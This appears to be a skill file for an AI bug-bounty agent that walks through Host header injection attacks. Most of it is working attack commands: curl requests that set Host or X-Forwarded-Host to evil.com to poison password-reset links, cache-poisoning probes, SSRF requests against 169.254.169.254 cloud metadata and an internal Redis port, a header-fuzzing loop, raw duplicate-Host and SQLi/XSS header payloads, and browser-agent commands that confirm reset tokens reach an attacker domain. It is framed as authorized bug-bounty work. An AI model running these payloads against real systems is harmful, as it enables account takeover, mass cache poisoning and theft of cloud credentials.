---
name: hunt-host-header
description: Hunt Host Header Injection — password reset poisoning → ATO, cache poisoning via unkeyed host, X-Forwarded-Host injection, SSRF via Host header, routing-based SSRF, OAuth redirect_uri poisoning. High to Critical when it leads to ATO or mass cache poisoning.
sources: hackerone_public, github
---
> ## READ COMPLETENESS (MANDATORY)
> This file may exceed the ~50 KB reader limit and be shown truncated.
> If the content below stops abruptly (or you cannot see the END-OF-SKILL
> marker at the bottom), continue reading from the cutoff via `offset`/`limit`
> until you reach that marker. Never test/payload/report before you have seen it.


# HUNT-HOST-HEADER — Host Header Injection

## Crown Jewel Targets

Host header injection that reaches password reset links = Critical (ATO for any user).

**Highest-value chains:**
- **Password reset poisoning → ATO** — server uses Host header to construct reset link, attacker sets Host: evil.com → victim's reset link points to attacker → token captured → full ATO
- **Cache poisoning via unkeyed Host** — CDN caches response with poisoned X-Forwarded-Host → mass XSS/redirect served to all users
- **Routing-based SSRF** — `Host: 169.254.169.254` in internal forward proxy → cloud metadata access
- **OAuth redirect_uri poisoning** — Host injection changes OAuth callback domain

---

## Attack Surface Signals

```
Any password reset / forgot-password endpoint
Any app behind CDN/reverse proxy (Cloudflare, Varnish, Nginx, HAProxy)
OAuth authorization endpoints
Absolute URLs constructed from request host
Email-sending endpoints
```

---

## Step-by-Step Hunting Methodology

### Phase 1 — Password Reset Poisoning
```bash
# Test Host header directly
curl -s -X POST https://$TARGET/forgot-password \
  -H "Host: evil.com" \
  -H "Content-Type: application/json" \
  -d '{"email": "your-test-account@target.com"}'

# X-Forwarded-Host (behind reverse proxy)
curl -s -X POST https://$TARGET/forgot-password \
  -H "Host: $TARGET" \
  -H "X-Forwarded-Host: evil.com" \
  -d "email=your-test-account@target.com"

# X-Host header
curl -s -X POST https://$TARGET/forgot-password \
  -H "Host: $TARGET" \
  -H "X-Host: evil.com" \
  -d "email=your-test-account@target.com"

# Port confusion
curl -s -X POST https://$TARGET/forgot-password \
  -H "Host: $TARGET:@evil.com" \
  -d "email=your-test-account@target.com"

# Check if reset email contains evil.com in reset link
# Use your own test account — never use another user's email
```

### Phase 2 — Cache Poisoning via Host Header
```bash
# Test if X-Forwarded-Host is reflected in response
curl -s https://$TARGET/ \
  -H "Host: $TARGET" \
  -H "X-Forwarded-Host: evil.com" | grep -i "evil.com"

# Check if response is cacheable
curl -sI https://$TARGET/ | grep -E "(Cache-Control|CF-Cache-Status|X-Cache|Age|Surrogate)"

# If reflected + cacheable = cache poison candidate
# Test with XSS payload (for PoC, use harmless signal first)
curl -s "https://$TARGET/" \
  -H "X-Forwarded-Host: collab-host.com"
# Check collab for DNS/HTTP callback
```

### Phase 3 — SSRF via Host Header
```bash
# Internal forward proxies may honor Host for routing
curl -s https://$TARGET/internal \
  -H "Host: 169.254.169.254"

# AWS metadata via Host-based SSRF
curl -s "https://$TARGET/" \
  -H "Host: 169.254.169.254" \
  -H "X-Original-URL: /latest/meta-data/"

# Port-based routing test
curl -s https://$TARGET/ \
  -H "Host: localhost:6379"  # Redis
```

### Phase 4 — OAuth / OIDC Poisoning
```bash
# Does OAuth flow use Host header for redirect_uri construction?
curl -s "https://$TARGET/oauth/authorize?response_type=code&client_id=app" \
  -H "Host: evil.com" | grep -i "redirect"
```

### Phase 5 — Header Fuzzing
```bash
# Headers to test
HOST_HEADERS=(
  "X-Forwarded-Host"
  "X-Host"
  "X-Forwarded-Server"
  "X-HTTP-Host-Override"
  "Forwarded"
  "X-Original-URL"
  "X-Rewrite-URL"
  "X-Override-URL"
  "X-Client-IP"
  "X-Remote-IP"
  "X-Remote-Addr"
)

for HEADER in "${HOST_HEADERS[@]}"; do
  RESULT=$(curl -s -I "https://$TARGET/forgot-password" \
    -H "$HEADER: evil.com" \
    -X POST -d "email=test@test.com" | head -20)
  echo "=== $HEADER ==="
  echo "$RESULT"
done
```

### Phase 6 — Advanced Techniques

**Duplicate Host header:**
```
GET /forgot-password HTTP/1.1
Host: vulnerable.com
Host: evil.com
```
Some servers (Nginx default, Tomcat) use the first; Apache uses the second. See which one the app honors.

**Line wrapping (space before Header):**
```
GET /forgot-password HTTP/1.1
 Host: vulnerable.com
Host: evil.com
```
The space-prefixed Host acts as a continuation marker, making the second `Host:` the effective value.

**Absolute URL:**
```
GET https://vulnerable.com/forgot-password HTTP/1.1
Host: evil.com
```
When an absolute URL is used in the request line, some proxies pass the Host header verbatim.

**Host header pattern bypasses:**
```
Host: vulnerable.com.evil.com
Host: evil.com/vulnerable.com
Host: vulnerable.com?.evil.com
Host: javascript:alert(1);            # XSS in debug/error modes
```

**Host header → SQLi:**
In some DB-driven virtual hosting resolvers, the Host value is unsanitized and passed directly into SQL queries. Test:
```
Host: vulnerable.com' OR '1'='1
```

**AEM /api.json cache poison:**
```
GET /api.json HTTP/1.1
Host: , X-Forwarded-Host: evil.com
```

---

## Chain Table

| Finding | Chain to | Impact |
|---------|----------|--------|
| Password reset reflects Host | Use test account, confirm evil.com in link | High - ATO for any user |
| Host reflected in response | Check if cacheable + add XSS payload | Cache poisoning |
| Internal proxy honors Host | Probe 169.254.169.254 | SSRF → cloud metadata |
| OAuth uses Host for redirect | Intercept auth code | ATO via OAuth code theft |

---

## Validate with headed browser

Before confirming exploitability, use the browser to validate in a real browser context. The AI Agent navigates a real Chromium instance to test client-side behavior that curl/Burp cannot simulate:

```bash
# Simulate victim clicking password reset link from poisoned Host header
openswarm-browser "Navigate to the password reset URL from the email (containing evil.com) and verify the browser sends the reset token to the attacker domain"

# Verify redirect chain manipulation via browser navigation
openswarm-browser "Go to https://target.com/forgot-password with Host: evil.com and follow the redirect chain in browser to confirm the Location header sends the user to evil.com"

# Direct extraction (no API key needed)
openswarm-browser extract <url> "<js_expression>"
```

Use direct `navigate`/`extract` commands when no AI agent is needed. Use the AI Agent (requires API key) for autonomous multi-step validation.

## Validation

- ✅ Password reset: evil.com appears in reset URL in your own test account's email
- ✅ Cache poison: fresh browser receives response with attacker-controlled content
- ✅ SSRF: cloud metadata or internal service response returned

**Severity:**
- Password reset → ATO for any user: High/Critical
- Cache poisoning → mass XSS: High
- SSRF → cloud metadata: High
- Reflected only in uncacheable, non-email response: Low
- CVSS 3.1: High (8.1 AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N) — password reset → ATO
- CVSS 3.1: High (8.1 AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:L/A:N) — cache poisoning → XSS
- CVSS 3.1: High (7.5 AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N) — SSRF via host header

---

<!-- END-OF-SKILL v1.0 — If you cannot see this marker, you did NOT read the full file. Continue reading (offset/limit) until you reach it before any testing. -->


